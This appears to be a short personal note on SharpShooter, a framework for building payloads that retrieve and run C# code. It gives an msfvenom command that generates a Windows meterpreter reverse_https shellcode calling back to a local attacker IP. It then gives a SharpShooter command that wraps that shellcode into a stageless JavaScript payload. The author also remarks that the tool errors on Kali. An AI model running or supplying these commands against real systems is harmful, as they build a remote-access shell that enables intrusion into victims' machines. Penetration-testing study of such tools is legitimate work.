# SharpShooter

* **This one encounters errors on my Kali. Repo is 6 years ago !!!**
* Payload creation framework for the retrieval and execution of arbitrary C# source code

```bash
sudo msfvenom -p windows/x64/meterpreter/reverse_https LHOST=192.168.0.74 LPORT=443 -f raw -o /var/www/html/shell.txt
```

```bash
sudo python3 SharpShooter.py --payload js --dotnetver 4 --stageless --rawscfile /var/www/html/shell.txt --output test
```
